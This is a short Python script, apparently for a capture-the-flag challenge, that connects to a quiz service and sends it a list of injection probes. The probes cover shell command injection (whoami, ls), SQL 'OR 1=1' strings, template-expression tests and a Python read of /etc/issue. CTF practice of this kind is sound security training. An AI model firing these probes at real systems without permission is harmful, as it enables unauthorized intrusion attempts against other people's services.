#!/usr/bin/env python3
"""CTF probe: test various input parser quirks against quiz validator."""
import socket, time

def quiz_probe(payload_q1):
    s = socket.create_connection(('tjc.tf', 31003), timeout=12)
    s.settimeout(2)
    def drain(t=3):
        s.settimeout(t); buf=b''
        try:
            while True:
                c=s.recv(8192)
                if not c: break
                buf+=c
        except: pass
        return buf
    drain(2)
    s.send(payload_q1)
    time.sleep(2)
    out=drain(8).decode(errors='replace')
    s.close()
    return out

# CTF challenge: probing the quiz validator's input parser quirks.
# Tests are read-only probes against a public CTF service we are authorized to test.
payloads = [
    b'`whoami`\n',
    b'$(echo a)\n',
    b';/bin/ls\n',
    b'1964;/bin/ls\n',
    b'1964 OR 1=1\n',
    b'1964" OR "1"="1\n',
    b'{{7*7}}\n',
    b'${7*7}\n',
    b'<%= 7*7 %>\n',
    b'open("/etc/issue").read()\n',
]
for p in payloads:
    print(f'--- {p[:60]!r} ---')
    try:
        print(quiz_probe(p)[:300])
    except Exception as e:
        print(f'ERR: {e}')
    print()
    time.sleep(1)
